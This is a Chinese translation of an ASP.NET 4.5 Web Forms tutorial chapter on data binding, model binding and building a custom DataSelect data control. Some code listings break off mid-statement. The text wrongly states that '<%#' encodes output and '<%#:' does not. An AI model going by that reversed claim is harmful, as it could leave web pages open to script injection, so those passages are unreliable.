在本章中，我们使用 Visual Studio 的 `ASP.NET 空 Web 应用程序` 项目模板创建了一个名为 `Data` 的新项目。我们创建了一个名为 `Models` 的文件夹，并在其中添加了一个名为 `Product.cs` 的类文件，其内容如清单 35-1 所示。

**清单 35-1.** `Models/Product.cs` 文件的内容

```csharp
using System;  namespace Data.Models {     [Serializable]     public class Product {         public int ProductID { get; set; }         public string Name { get; set; }         public string Description { get; set; }         public decimal Price { get; set; }         public string Category { get; set; }     } }
```

`Product` 类与我们在第 1 部分中用于 SportsStore 应用程序的类相同。我们将创建一个简单的 `Product` 对象存储库，并将其保存在内存中——这样做是因为我们将演示如何使用控件编辑数据，并且希望能够将存储库的内容重置为已知状态。

![image](img/sq.jpg) **提示** 我们应用了 `Serializable` 属性，因为稍后在本章中，我们将把 `Product` 对象存储在视图状态中。有关视图状态工作原理的详细信息，请参阅第 32 章。

我们创建了 `Models/Repository` 文件夹，并添加了一个名为 `Repository.cs` 的新类文件，其内容如清单 35-2 所示。

**清单 35-2.** `Models/Repository/Repository.cs` 文件的内容

```csharp
using System.Collections.Generic; using System.Linq;  namespace Data.Models.Repository {      public class Repository {         private static Dictionary<int, Product> data = new Dictionary<int,Product>();          public IEnumerable<Product> Products {             get {                 return data.
```


```csharp
public void SaveProduct(Product product) {
    data[product.ProductID] = product;
}

public void DeleteProduct(Product product) {
    if (data.ContainsKey(product.ProductID)) {
        data.Remove(product.ProductID);
    }
}

public void AddProduct(Product product) {
    product.ProductID = Products.Select(p => p.ProductID).Max() + 1;
    SaveProduct(product);
}

static Repository() {
    Product[] dataArray = new Product[] {
        new Product { Name = "Kayak", Category = "Watersports", Price = 275M},
        new Product { Name = "Lifejacket", Category = "Watersports",  Price = 48.95M},
        new Product { Name = "Soccer Ball", Category = "Soccer", Price = 19.50M},
        new Product { Name = "Corner Flags", Category = "Soccer",  Price = 34.95M},
        new Product { Name = "Stadium", Category = "Soccer", Price = 79500M},
        new Product { Name = "Thinking Cap", Category = "Chess", Price = 16M},
        new Product { Name = "Unsteady Chair", Category = "Chess",  Price = 29.95M},
        new Product { Name = "Human Chess Board", Category = "Chess",  Price = 75M},
        new Product { Name = "Bling-Bling King", Category = "Chess",  Price = 1200M},
    };

    for (int i = 0; i < dataArray.Length; i++) {
        dataArray[i].ProductID = i;
        data[i] = dataArray[i];
    }
}
```

`Repository`类定义了一个属性来检索所有可用的`Product`对象，以及`SaveProduct`、`DeleteProduct`和`AddProduct`方法来更新、删除和插入`Product`对象。我们使用静态构造函数填充仓库，这意味着只要应用程序运行，我们对数据所做的更改就是持久的，但在应用程序重新启动时会重置为初始状态。我们使用了第 6 章中的产品信息来填充仓库，但省略了描述，因为本章中不会用到它们。为了显示数据，我们添加了一个名为`Default.aspx`的 Web 窗体，其内容见清单 35-3。

***清单 35-3***. `Default.aspx`文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Data.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        th, td { text-align: left;}
        td {padding-bottom: 5px;}
        th, table { border-bottom: solid thin black;}
        th:last-child, td:last-child { text-align: right;}
        body { font-family: "Arial Narrow", sans-serif;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <table>
                <tr><th>Name</th><th>Category</th><th>Price</th></tr>
                <asp:Repeater ItemType="Data.Models.Product"
                        SelectMethod="GetProductData" runat="server">
                    <ItemTemplate>
                        <tr>
                            <td><%#: Item.Name %></td>
                            <td><%#: Item.Category %></td>
                            <td><%#: Item.Price.ToString("F2") %></td>
                        </tr>
                    </ItemTemplate>
                </asp:Repeater>
            </table>
        </div>
        <div>
            Filter:
            <select name="filterSelect">
                <asp:Repeater ItemType="System.String"
                        SelectMethod="GetCategories" runat="server">
                    <ItemTemplate>
                        <option><%# Item %></option>
                    </ItemTemplate>
                </asp:Repeater>
            </select>
            <button type="submit">Submit</button>
        </div>
    </form>
</body>
</html>
```

在这个 Web 窗体中，我们使用`Repeater`控件为`table`元素生成行，使用了与第 33 章中演示的相同技术，从名为`GetProductData`的代码隐藏方法获取`Product`对象。我们使用第二个`Repeater`为`select`元素生成`option`元素，从名为`GetCategories`的代码隐藏方法获取`string`值。你可以在清单 35-4 中看到我们如何实现这两个方法，该清单显示了`Default.aspx.cs`代码隐藏文件的内容。

***清单 35-4***. `Default.aspx.cs`代码隐藏文件的内容

```csharp
using System.Collections.Generic;
using System.Linq;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<Product> GetProductData() {
            return new Repository().Products;
        }

        public IEnumerable<string> GetCategories() {
            return new Repository().Products
                .Select(p => p.Category).Distinct().OrderBy(c => c);
        }
    }
}
```

`GetProductData`方法创建一个新的`Repository`并返回`Products`属性，该属性返回仓库中所有`Product`对象的序列。`GetCategories`方法也创建一个新的`Repository`对象并读取`Products`属性，但它使用 LINQ 创建`Category`值的序列，使用`Distinct`方法去除重复项，并使用`OrderBy`方法按字母顺序排序。启动应用程序即可看到此 Web 窗体生成的响应——默认会请求`Default.aspx` Web 窗体，如图 35-1 所示。

![9781430242543_Fig35-01.jpg](img/9781430242543_Fig35-01.jpg)

图 35-1. 在`Default.aspx` Web 窗体中显示数据

如你所见，第一个`Repeater`控件为表格生成行。`select`元素目前没有任何效果——我们稍后会将其连接起来。

### 理解数据绑定

我们经常使用`Repeater`控件——它简单灵活，几乎可以应用于任何情况。我们将在第 36 章中更深入地解释此控件的功能，但首先，我们将使用`Repeater`来解释支撑所有数据控件的一些核心功能。

#### 配置数据绑定

ASP.NET 包含一系列数据控件，它们的复杂性各不相同。`Repeater`控件是最简单的控件之一，这也是我们经常使用它的原因之一。我们依赖两个属性来驱动`Repeater`控件：`ItemType`和`SelectMethod`，本章中使用的所有数据控件以及我们在第 36 章和第 37 章中描述的控件都支持这两个属性。

##### 指定数据项类型

`ItemType`属性告诉数据控件我们正在处理哪种数据对象——由于控件知道数据类型，因此这些数据控件被称为*强类型*的。`Default.aspx` Web 窗体中的`Repeater`控件配置为处理`Person`和`string`类型。指定数据类型时，必须使用其命名空间限定类型名称，对于`Person`类型，这意味着该属性必须设置为`Data.Models.Product`，如下所示：

```aspx
... <asp:Repeater ItemType="Data.Models.Product" SelectMethod="GetProductData"
    runat="server"> ...
```


`ItemType`属性不能与引用常用类型的 C#关键字（如`int`和`string`）一起使用。相反，我们必须指定`System`命名空间中对应的类型。对于`string`值，我们必须指定`System.String`，如下所示：

```
<asp:Repeater ItemType="System.String" SelectMethod="GetCategories" runat="server">
```

并非所有 C#程序员都了解关键字与`System`命名空间中类型之间的映射关系，因此我们在表 35-1 中提供了一个快速总结。

表 35-1. C#关键字及对应的系统值类型

| 关键字 | 类型 |
| --- | --- |
| `sbyte` | `System.SByte` |
| `byte` | `System.Byte` |
| `short` | `System.Int16` |
| `ushort` | `System.UInt16` |
| `int` | `System.Int32` |
| `uint` | `System.UInt32` |
| `long` | `System.Int64` |
| `ulong` | `System.UInt64` |
| `float` | `System.Single` |
| `double` | `System.Double` |
| `decimal` | `System.Decimal` |

### 指定数据源

`SelectMethod`属性指定了代码隐藏类中一个方法的名称，控件将从该方法获取数据。对于`Default.aspx`文件中生成`table`行的`Repeater`，我们指定了`GetProductData`方法，其定义如下：

```
public IEnumerable<Product> GetProductData() {
    return new Repository().Products;
}
```

`GetProductData`方法是一个*数据方法*的示例，正如你将了解到的，为控件提供数据只是数据方法的用途之一。ASP.NET 4.5 中数据绑定支持的主要改进之一在于，我们可以以任何想要的方式实现数据方法——早期版本的 ASP.NET 限制更多，并且在整个应用程序的 Web Forms 中，数据存储的知识常常需要重复。

利用 ASP.NET 4.5 的数据绑定支持、Entity Framework 以及我们在第 1 部分中介绍的仓库模型，实现`GetProductData`方法所需的代码非常简单——这正是我们想要的，因为这意味着获取`Product`对象的细节都包含在仓库类中，而不会在其他地方重复。

哪些方法可以用作数据方法有一些限制。首先，它们必须是方法——这似乎显而易见，但在 C#中，使用属性来获取和设置数据是很自然的。属性不被支持，这是因为数据绑定与模型绑定结合的方式，我们稍后会描述这种组合（我们在第 34 章中描述了模型绑定）。

数据方法必须是`public`的。这会引起混淆，因为代码隐藏类中的大多数方法都被标记为`protected`，以便它们只能被当前类及其子类访问，考虑到动态类是从 Web Forms 和用户控件生成的（如第 12 章所述），这一点很重要。数据方法需要是`public`的，因为像`Repeater`这样的控件并不是代码隐藏类的子类，甚至不在同一个程序集中（这阻止了`internal`关键字的使用）。

数据方法必须返回由应用于控件的`ItemType`属性指定的数据类型，或者返回该类型的序列，例如`IEnumerable<T>`，这也是我们倾向于使用的。如果你的方法没有数据要提供，可以返回`null`或一个空序列。

### 绑定数据值

我们使用数据绑定代码块来显示数据值，这些代码块从数据方法提供的数据对象中显示值。正如我们在第 12 章中所述，有两种数据绑定代码块：一种对数据进行编码（其开始标记为`<%#`），另一种不对数据进行编码（其开始标记为`<%#:`——注意额外的冒号字符）。

如前面章节所示，对数据值进行编码是一个好主意，除非你确定这些值不包含浏览器会解释为 HTML 的字符。

当我们使用数据绑定时，特殊关键字`Item`用于引用当前正在处理的数据项。例如，对于`Default.aspx` Web Form 中的`Repeater`控件，我们使用`Item`关键字来处理`GetProductData`和`GetCategories`方法生成的每个对象。`Item`引用的对象类型是从应用于控件的`ItemType`属性推断出来的，这意味着我们可以引用完整的数据对象，就像我们对类别所做的那样，使用如下语句：

```
<option><%# Item %></option>
```

`GetCategories`方法返回一个`string`值的序列，因此以这种方式使用`Item`会告诉`Repeater`控件将`string`的值插入到`option`元素中。对于更复杂的类型，例如`Person`模型类，我们可以引用属性和方法，如下所示：

```
<tr>
    <td><%#: Item.Name %></td>
    <td><%#: Item.Category %></td>
    <td><%#: Item.Price.ToString("F2") %></td>
</tr>
```

我们将`Name`、`Category`和`Price`属性的值插入到`td`元素中，以填充表格行。注意，我们调用了`ToString`方法来格式化`Price`属性——使用`Item`的数据绑定代码块会被评估为 C#代码片段，这意味着我们可以执行简单的操作来格式化和操作值。

![image](img/sq.jpg) **提示** `Item`执行单向数据绑定，这意味着数据在控件中显示并呈现给用户。数据绑定代码块也可以引用`BindItem`，它允许控件显示*和*修改数据对象，这一特性称为双向数据绑定。我们将在第 37 章中向你展示其工作原理。

### 从数据绑定方法操作数据

在第 34 章中，我们向你展示了如何将模型绑定属性应用于数据方法的参数，以改变我们生成的数据。使用模型绑定属性是我们改变提供给数据控件的数据的方式。在`Default.aspx` Web Form 中，我们添加了一个`select`元素，该元素填充了数据存储中产品的类别，在清单 35-5 中，你可以看到我们如何在代码隐藏文件中连接这个`select`元素，以便它可以用于过滤表格中显示的数据。

***清单 35-5***. 在 Default.aspx.cs 代码隐藏文件中过滤产品数据

```
using System.Collections.Generic;
using System.Linq;
using System.Web.ModelBinding;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<Product> GetProductData([Form] string filterSelect) {
            var productData = new Repository().Products;
            return (filterSelect ?? "All") == "All" ? productData
                : productData.Where(p => p.Category == filterSelect);
        }

        public IEnumerable<string> GetCategories() {
            return new string[] {"All"}.Concat(new Repository().Products
                    .Select(p => p.Category).Distinct().OrderBy(c => c));
        }
    }
}
```

这个文件中只有几行代码，但它们汇集了一些重要的 ASP.NET 特性。我们向`GetProductData`方法添加了一个名为`filterSelect`的参数，并用`Form`模型绑定属性进行了修饰。正如我们在第 34 章中解释的，`Form`元素将从请求表单数据中获取一个值，这意味着我们的`filterSelect`参数将被设置为用户在`Default.aspx` Web Form 中使用`select`元素选择的类别。



`filterSelect`参数在请求中没有表单数据时为`null`，因此我们将`null`值与`All`值合并，以返回所有`Product`数据项。`All`值很重要，因为我们需要为用户提供禁用数据筛选的能力——为此，您可以看到我们已更新`GetCategories`方法，使用 LINQ 的`Concat`方法确保`select`元素显示的第一个值是`All`，从而将所有内容完美地结合在一起。您可以通过启动应用程序、请求`Default.aspx` Web 表单、从`select`元素中选择一个类别并单击 Submit 按钮来查看效果。只会显示您所选类别中的产品，如图 35-2 所示，该图展示了选择`Chess`类别的效果。

![9781430242543_Fig35-02.jpg](img/9781430242543_Fig35-02.jpg)

图 35-2. 仅显示所选类别中的项目

您现在已经意识到我们喜欢使用 LINQ，并且能够从数据绑定方法向控件返回`IEnumerable<T>`数据对象序列，这使得我们能够基于模型绑定值，以简洁、清晰和简单的代码轻松更改提供给控件的数据。

### 组合元素与数据控件

在前面的示例中，您可能已经注意到，在表单提交后，`select`元素会重置为其初始值。您可以在图 35-2 中看到这一点，其中显示了`Chess`类别中的产品，但`select`元素显示的值是`All`。

在第 33 章中，我们向您展示了使用服务器端控件的好处之一是它们能保持其状态，因此用户在请求中提交的值会用于设置响应中控件的值。但是，当我们使用`Repeater`控件生成`option`元素时，无法应用服务器端的`select`元素。问题在于，用于表示服务器端`select`元素的`HtmlSelect`控件在解析 Web 表单中的标记时，不知道如何处理嵌套的`Repeater`控件——因此它会抛出异常。通常，服务器端 HTML 元素无法处理嵌套的数据控件，我们必须通过其他方式解决状态问题。以下各节演示了一些不同的技术。

#### 通过数据投影管理状态

第一种技术是通过嵌套的`Repeater`控件生成的`option`元素来处理`select`元素的状态。这需要使用一个新的模型类来创建数据的视图——称为*视图模型*。您可以在清单 35-6 的`Default.aspx.cs`代码隐藏文件中看到我们如何定义视图模型并应用它。

***清单 35-6***. 在 Default.aspx.cs 文件中创建并应用视图模型

```csharp
using System.Collections.Generic;
using System.Linq;
using System.Web.ModelBinding;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public class CategoryView {
        public string Name { get; set; }
        public string Selected { get; set; }
    }

    public partial class Default : System.Web.UI.Page {

        public IEnumerable<Product> GetProductData([Form] string filterSelect) {
            var productData = new Repository().Products;
            return (filterSelect ?? "All") == "All" ? productData
                : productData.Where(p => p.Category == filterSelect);
        }

        public IEnumerable<CategoryView> GetCategories([Form] string filterSelect) {
            return new string[] { "All" }.Concat(new Repository().Products
                .Select(p => p.Category).Distinct().OrderBy(c => c))
                .Select(c => new CategoryView {
                    Name = c, Selected = (c == (filterSelect ?? "All"))
                        ? "selected=\"selected\"" : null
                });
        }
    }
}
```

我们定义了一个名为`CategoryView`的新视图模型类，它定义了`Name`和`Selected`属性，两者都是字符串值。`Name`属性将把类别名称从数据方法传递到数据控件，而`Selected`属性将包含一个属性字符串，我们将把它插入到每个`option`元素的开始标签中。我们选择`select`元素作为此示例的原因之一是，`option`元素是通过`selected`属性的*存在*（而非其*值*）来标记为选中的，这使得问题更加复杂。

我们更改了`GetCategories`方法的返回类型，使其返回`CategoryView`对象的序列，我们使用 LINQ 的`Select`方法生成这些对象。这被称为*数据投影*——LINQ 使这变得容易。

结果是，我们生成的一个`CategoryView`对象的`Selected`属性值为`selected="selected"`。我们通过在`GetCategories`方法的新参数上应用`Form`模型绑定属性来确定是哪个`CategoryView`对象，从而轻松获取表单值，并在请求和响应之间保持状态。在清单 35-7 中，您可以看到我们如何在`Default.aspx` Web 表单中应用新的视图模型类型来保留用户的选择。

***清单 35-7***. 在 Default.aspx 文件中应用视图模型

```aspx
...
<div>
    Filter:
        <select name="filterSelect">
        <asp:Repeater ItemType="Data.CategoryView"
                SelectMethod="GetCategories" runat="server">
            <ItemTemplate>
                <option <%# Item.Selected %>><%# Item.Name %></option>
            </ItemTemplate>
        </asp:Repeater>
    </select>
    <button type="submit">Submit</button>
</div>
...
```

这是一种有些冗长的方法，但它演示了如何使用数据绑定、模型绑定和 LINQ 以任何格式生成和转换任何数据，以创建我们想要的 HTML。您可以通过启动应用程序、请求`Default.aspx` Web 表单、从`select`元素中选择一个类别并单击 Submit 按钮来查看效果。`select`元素现在能正确显示您选择的类别，如图 35-3 所示。

![9781430242543_Fig35-03.jpg](img/9781430242543_Fig35-03.jpg)

图 35-3. 确保 select 元素具有状态

#### 使用不同的控件

前面的技术本质上是绕过了服务器端`select`元素实现方式及其对其包含元素所做假设的限制。我们展示这种变通方法是因为它演示了数据绑定系统的灵活性，但您完全可以通过选择不同的数据控件来避开这个问题。

作为一般指导，如果您发现自己为了获得所需效果而创建越来越巧妙和复杂的绑定，您应该停下来问问自己是否正在使用最合适的数据控件。每个人都会偏向于自己最喜欢的控件——对我们来说，这是`Repeater`——这可能会导致错失简化应用程序的机会，而其他控件可能更适合。

对于我们的`select`元素状态问题，解决方案很明确——通过使用专门为解决此问题而设计的`DropDownList`控件，我们可以让事情变得简单得多。在清单 35-8 中，您可以看到我们如何使用`DropDownList`控件来替换`Default.aspx` Web 表单中的`select`元素和其中一个`Repeater`控件。



***清单 35-8***. 将 `DropDownList` 控件应用于 `Default.aspx` Web 窗体

```
...
<div>
    Filter:
    <asp:DropDownList id="ddList" runat="server"
        ItemType="System.String" SelectMethod="GetCategories" />
    <button type="submit">Submit</button>
</div>
...
```

我们已将 `select` 元素和 `Repeater` 控件替换为 `DropDownList` 控件，该控件会创建一个 `select` 元素，并用数据方法中的值填充它。我们将在第 36 章中详细描述此控件，但它适用于 `string` 值，因此我们必须更新代码隐藏类，以确保 `GetCategories` 方法生成适当的数据类型，如清单 35-9 所示。

***清单 35-9***. 更新 `Default.aspx.cs` 代码隐藏文件以支持 `DropDownList` 控件

```
using System.Collections.Generic;
using System.Linq;
using System.Web.ModelBinding;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class Default : System.Web.UI.Page {
        public IEnumerable<Product> GetProductData(
                [Control("ddList", "SelectedValue")] string filterSelect) {
            var productData = new Repository().Products;
            return (filterSelect ?? "All") == "All" ? productData
                : productData.Where(p => p.Category == filterSelect);
        }

        public IEnumerable<string> GetCategories() {
            return new string[] { "All" }.Concat(new Repository().Products
                .Select(p => p.Category).Distinct().OrderBy(c => c));
        }
    }
}
```

我们还必须更改 `GetProductData` 方法——因为我们不再直接生成 `select` 元素，所以读取它创建的表单值是一种不良实践，以防控件的实现发生变化。相反，我们使用了 `Control` 模型绑定属性来从 `DropDownList` 控件获取 `SelectedValue` 属性的值，这使我们能够确定用户选择了哪个 `option` 元素。`DropDownList` 控件管理自己的选择状态，这意味着我们不必使用视图模型类，从而得到更简洁的代码隐藏类和 `.aspx` 文件中更简单的标记。

### 编写自定义数据控件

我们可能喜欢使用 `Repeater` 控件，但很明显，当我们改用 `DropDownList` 控件时，问题变得更简单了。在实际项目中，选择合适的控件可能困难得多——你通常需要在复杂性（例如我们为使 `Repeater` 生成所需输出而采取的变通方法）和与不完全符合你要求的控件妥协（我们在第 36 章中描述了 `DropDownList` 控件的局限性）之间做出选择。在这些情况下，你应该考虑创建自己的数据控件——这个过程很简单，并且基于我们在前面章节中演示的技术。为了演示，我们在示例项目中创建了一个名为 `Controls` 的文件夹，并向其中添加了一个名为 `DataSelect.cs` 的类文件。你可以在清单 35-10 中看到 `DataSelect.cs` 文件的内容。

***清单 35-10***. `Controls/DataSelect.cs` 文件的内容

```
using System.Collections;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data.Controls {
    public class DataSelect : DataBoundControl {
        private string[] dataArray;

        public DataSelect() {
            Init += (src, args) => {
                ViewStateMode = System.Web.UI.ViewStateMode.Disabled;
            };
        }

        public string Value {
            get { return Context.Request.Form[GetId("customSelect")]; }
        }

        protected override void PerformDataBinding(IEnumerable data) {
            dataArray = data.Cast<string>().ToArray();
        }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("customSelect"));
            writer.RenderBeginTag(HtmlTextWriterTag.Select);
            for (int i = 0; i < dataArray.Length; i++) {
                writer.AddAttribute(HtmlTextWriterAttribute.Value, dataArray[i]);
                if ((i == 0 && Value == null) || dataArray[i] == Value) {
                    writer.AddAttribute(HtmlTextWriterAttribute.Selected, "selected");
                }
                writer.RenderBeginTag(HtmlTextWriterTag.Option);
                writer.Write(dataArray[i]);
                writer.RenderEndTag();
            }
            writer.RenderEndTag();
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

数据控件的基类是 `DataBoundControl`。它使创建自定义数据控件变得简单易行，并在后台处理模型绑定属性和数据方法。我们必须重写 `PerformDataBinding` 方法，当 ASP.NET 从数据方法传递数据供我们处理时，会调用该方法。`PerformDataBinding` 方法接收一个对象序列，在我们的自定义类中，我们将这些对象转换为字符串并存储在实例变量中。目前，我们只处理字符串数据值，但稍后会在本章中扩展支持范围。

![image](img/sq.jpg) **提示** 如果你想创建一个能够支持模板中的其他控件并接收它们事件的控件，你需要使用 `CompositeDataBoundControl` 作为基类（如果不需要支持数据绑定，则使用 `CompositeControl`），并实现 `CreateChildControls` 方法。你可以在第 38 章中看到一个支持模板中控件（及其事件）的自定义控件示例。

当 ASP.NET 希望我们的控件为响应生成输出时，会调用 `RenderContents` 方法；该方法的工作方式与我们构建的任何其他类型的自定义服务器控件相同。我们会收到一个 `HtmlTextWriter` 对象——我们在第 31 章中描述过它——然后我们生成一个 `select` 元素，并用从 `PerformDataBinding` 方法提供的数据创建的 `option` 元素填充它。如果处理的是包含表单数据的请求，我们会保留所选的 `option` 元素；否则，选择第一个 `option` 元素。结果是一个数据驱动的 `select` 元素，它通过 `Value` 属性公开用户的选择。在清单 35-11 中，你可以看到我们如何将 `DataSelect` 控件应用于 `Default.aspx` Web 窗体。

***清单 35-11***. 在 `Default.aspx` 文件中应用 `DataSelect` 控件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Data.Default" %>

<%@ Register TagPrefix="CC" Assembly="Data" Namespace="Data.Controls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        th, td { text-align: left;}
        td {padding-bottom: 5px;}
        th, table { border-bottom: solid thin black;}
        th:last-child, td:last-child { text-align: right;}
        body { font-family: "Arial Narrow", sans-serif;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <table>
                <tr><th>Name</th><th>Category</th><th>Price</th></tr>
                <asp:Repeater ItemType="Data.Models.
```



我们给控件指定了`ID`值为`dSelect`，并指定数据值将来自`GetCategories`方法。我们没有应用`ItemType`属性，因为该控件目前仅支持`string`值。最后需要调整的是`Default.aspx.cs`代码隐藏文件，以便使用`DataSelect`控件的`Value`属性来过滤表格中显示的数据，如清单 35-12 所示。

***清单 35-12***. 更新`Default.aspx.cs`文件以使用`DataSelect`控件

```csharp
using System.Collections.Generic;
using System.Linq;
using System.Web.ModelBinding;
using System.Web.UI.WebControls;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class Default : System.Web.UI.Page {
        public IEnumerable<Product> GetProductData(
                [Control("dSelect", "Value")] string filterSelect) {
            var productData = new Repository().Products;
            return (filterSelect ?? "All") == "All" ? productData
                : productData.Where(p => p.Category == filterSelect);
        }

        public IEnumerable<string> GetCategories() {
            return new string[] { "All" }.Concat(new Repository().Products
                .Select(p => p.Category).Distinct().OrderBy(c => c));
        }
    }
}
```

结果与前两个示例的外观和操作方式相同，但它为我们理解数据控件的工作原理奠定了基础，并使我们能够定制行为以完美适应项目需求。

### 管理数据控件的视图状态

`DataSelect`类包含一个构造函数，该构造函数通过禁用视图状态来处理`Init`事件，如下所示：

```csharp
public DataSelect() {
    Init += (src, args) => {
        ViewStateMode = System.Web.UI.ViewStateMode.Disabled;
    };
}
```

视图状态与数据控件之间的关系可能令人困惑。我们为自定义控件禁用了视图状态，以便在演示数据控件基本工作原理的同时，尽可能保持代码简单。在实际应用中，像这样禁用视图状态并非好主意，因为它强制了一种本应由应用该控件的 Web Form 开发者选择的行为——在这种情况下，我们通过为每个请求查询数据仓库中的类别数据（即使数据未发生变化）而预先做出了这个决定。

当视图状态功能启用时，数据控件应使用它来缓存数据——但这需要小心处理，因为当视图状态启用时，`PerformDataBinding`方法仅在客户端的初始请求时被调用，后续请求则不会。我们需要考虑到`RenderContents`方法可能在未先调用`PerformDataBinding`的情况下被调用。您可以在清单 35-13 中看到我们如何处理这种情况。

***清单 35-13***. 在`Custom/DataSelect.cs`文件中添加视图状态支持

```csharp
using System.Collections;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data.Controls {
    public class DataSelect : DataBoundControl {
        private string[] dataArray;

        public DataSelect() {
            Load += (src, args) => {
                dataArray = ViewState["data"] as string[];
                if (dataArray == null) {
                    DataBind();
                }
            };
        }

        public string Value {
            get { return Context.Request.Form[GetId("customSelect")]; }
        }

        protected override void PerformDataBinding(IEnumerable data) {
            ViewState["data"] = dataArray = data.Cast<string>().ToArray();
        }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("customSelect"));
            writer.RenderBeginTag(HtmlTextWriterTag.Select);
            for (int i = 0; i < dataArray.Length; i++) {
                writer.AddAttribute(HtmlTextWriterAttribute.Value, dataArray[i]);
                if ((i == 0 && Value == null) || dataArray[i] == Value) {
                    writer.AddAttribute(HtmlTextWriterAttribute.Selected, "selected");
                }
                writer.RenderBeginTag(HtmlTextWriterTag.Option);
                writer.Write(dataArray[i]);
                writer.RenderEndTag();
            }
            writer.RenderEndTag();
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

这些更改简单但意义重大——我们在`PerformDataBinding`方法中将数据存储到视图状态中，并在后续请求的构造函数中检索这些数据。如果在构造函数中没有获取到任何数据（无论是由于视图状态被禁用，还是因为这是客户端对 Web Form 的初始请求），那么我们会调用`DataBind`方法，这将促使 ASP.NET 调用`PerformDataBinding`方法并提供新数据。

`DataBind`方法是处理视图状态和数据控件的关键，它也可以被其他控件以及包含该控件的 Web Form 的代码隐藏类调用。使用数据控件时的常见问题是：不显示任何数据，或者数据更新被忽略——这两个问题都是由过时的视图状态引起的，可以通过调用`DataBind`来解决；这就是为什么我们在本章中单独用一节来讨论视图状态的处理。

![image](img/sq.jpg) **注意**：当您向为控件提供数据的数据方法应用模型绑定属性时，`PerformDataBinding`方法*总是*会被调用。因此，当您已缓存视图状态数据时，不应忽略对`PerformDataBinding`方法的调用——通过数据方法提供的数据始终具有优先权。

数据控件在执行数据绑定时会触发`DataBinding`事件，您可以在第 36 章中看到如何处理此事件的示例。

### 向自定义数据控件添加模板

要创建一个真正有用的数据控件，我们需要能够支持*模板*，这提供了对`Item`关键字和`ItemType`属性的支持——从而产生一个*强类型的数据控件*。数据控件不一定要支持模板，但这样做会使数据控件更灵活且更易于使用。我们可以处理来自数据方法的任何数据类型，并仅挑选出生成内容所需的属性——例如，就像我们在`Default.aspx` Web Form 中使用`Repeater`控件生成表格行时所做的那样。在清单 35-14 中，您可以看到我们如何为`DataSelect`控件类添加模板支持。

***清单 35-14***. 在`DataSelect.cs`文件中添加对模板的支持

```csharp
using System.Collections;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data.
```


```csharp
Controls {
    public class DataSelect : DataBoundControl, INamingContainer {
        private object[] dataArray;

        public DataSelect() {
            Load += (src, args) => {
                dataArray = ViewState["data"] as object[];
                if (dataArray == null) {
                    DataBind();
                }
            };
        }

        public string Value {
            get { return Context.Request.Form[GetId("customSelect")]; }
        }

        [TemplateContainer(typeof(ElementItem))]
        public ITemplate ItemTemplate { get; set; }

        protected override void PerformDataBinding(IEnumerable data) {
            ViewState["data"] = dataArray = data.Cast<object>().ToArray();
        }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("customSelect"));
            writer.RenderBeginTag(HtmlTextWriterTag.Select);
            for (int i = 0; i < dataArray.Length; i++) {
                ElementItem elem = new ElementItem(i, dataArray[i]);
                ItemTemplate.InstantiateIn(elem);
                elem.DataBind();
                elem.RenderControl(writer);
            }
            writer.RenderEndTag();
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }

    public class ElementItem : Control, IDataItemContainer {
        public ElementItem(int index, object dataItem) {
            DataItemIndex = index;
            DataItem = dataItem;
        }
        public object DataItem { get; set; }
        public int DataItemIndex { get; set; }
        public int DisplayIndex {
            get { return DataItemIndex; }
        }
    }
}
```

为模板添加支持很容易，尽管这涉及一些从早期 ASP.NET 版本数据绑定中遗留下来的改动。在接下来的章节中，我们将解释对 `DataSelect` 类所做的每一项改动。

![image](img/sq.jpg) **提示** 请注意，我们将 `dataArray` 字段的类型改为了 `object` 数组。在使用模板时，你无法对数据方法将提供的对象类型做出任何假设。数据控件仅能与已应用 `Serializable` 特性的数据对象配合使用，因为数据是通过视图数据功能存储的。这就是我们在本章开头对 `Product` 类应用该特性的原因。

### 启用 Item 关键字

我们需要做的第一件事是在控件中实现 `INamingContainer` 接口，使用以下语句：

```csharp
... public class DataSelect : DataBoundControl,INamingContainer { ...
```

ASP.NET 控件模板通过动态代码生成来处理，使用的技术类似于我们在第 12 章中为 Web Forms 和用户控件所描述的技术。模板中包含的 HTML 片段会被转换为一个类，而我们在代码块中使用的 `Item` 关键字被定义为该类的一个属性——但前提是我们实现了 `INamingContainer` 接口。`INamingContainer` 类不需要向控件类添加任何新成员——但为了在数据绑定代码块中支持 `Item` 关键字，必须将其添加到控件中。该接口本身由 ASP.NET 在生成控件 ID 时使用（我们在第 31 章中描述过），在其他情况下我们并不关心它。

### 定义模板容器

模板需要使用一个容器控件，该控件充当单个数据项的包装器，并作为模板与数据控件之间的桥梁；这意味着我们必须定义一个派生自 `Control` 并实现 `IDataItemContainer` 接口的类。

